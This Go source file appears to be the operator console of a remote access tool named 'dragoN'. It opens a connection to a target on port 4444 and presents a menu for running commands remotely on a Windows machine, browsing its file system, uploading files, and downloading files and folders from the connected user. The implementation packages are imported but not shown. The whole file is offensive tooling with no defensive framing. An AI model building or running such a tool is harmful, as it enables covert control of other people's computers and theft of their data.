package main

import (
	"bufio"
	//"bytes"
	"fmt"
	"log"
	"dragoN/core/executeCommandsWindows"
	"dragoN/core/establishConnection"
	"dragoN/core/Move"
	"dragoN/core/upload"
	"dragoN/core/download"
	//"net"
	"os"
	"strings"
)






func DisplayError (err error){
	if err != nil{
		fmt.Println(err)
	}
}
	
func options(){
	fmt.Println()
	fmt.Println("\t[1] Execute commands: ")
	fmt.Println("\t[2] i like to move it, move it: ")
	fmt.Println("\t[3] upload: ")
	fmt.Println("\t[4] DownloadFCli: ")
	fmt.Println("\t[5] Dl folders: ")
	fmt.Println("\t[99] Exit")
	fmt.Println()
}





func main() {

	//var connection net.Conn

	IP := ""

	PORT := "4444"

	connection, err := Connection.ConnectWithPerson(IP, PORT)
	if err != nil{
		log.Fatal(err)
	}
	defer connection.Close()
	fmt.Println("[+] Connection established: ", connection.RemoteAddr().String())
	//exeto ot tuk nadolu 58
	reader := bufio.NewReader(os.Stdin)
	
	loopControl := true

	for loopControl{
		options()
		fmt.Printf("[+] Enter option: ")
		user_input_raw, err := reader.ReadString('\n')
		if err != nil{
			fmt.Println(err)
			continue
		}

		connection.Write([]byte(user_input_raw))

		user_input := strings.TrimSuffix(user_input_raw, "\n")

		switch{
		case user_input == "1":
			fmt.Println("[+] Command execution")
			err := ExecuteCommandsWindows.ExecuteCommandRemotelyWindows(connection)
			DisplayError(err)
			
		case user_input =="2":
		fmt.Println("[+] File sys navigation")
		err = Move.NavigateFS(connection)
		DisplayError(err)

		case user_input =="3":
			fmt.Println("[+]Upload")
			err = Upload.UploadF(connection)
			DisplayError(err)

		case user_input =="4":
			fmt.Println("[+]Dl from user")
			err = download.DownloadFCli(connection)
			DisplayError(err)



		case user_input =="5":
			fmt.Println("[+] Dl folders from server")
			err = download.DlFoldersFromServer(connection)
			DisplayError(err)

		case user_input == "99":
			fmt.Println("[+] Exiting the program")
			loopControl = false
		default:
			fmt.Println("[-] Invalid option")
		}

	}
	
}

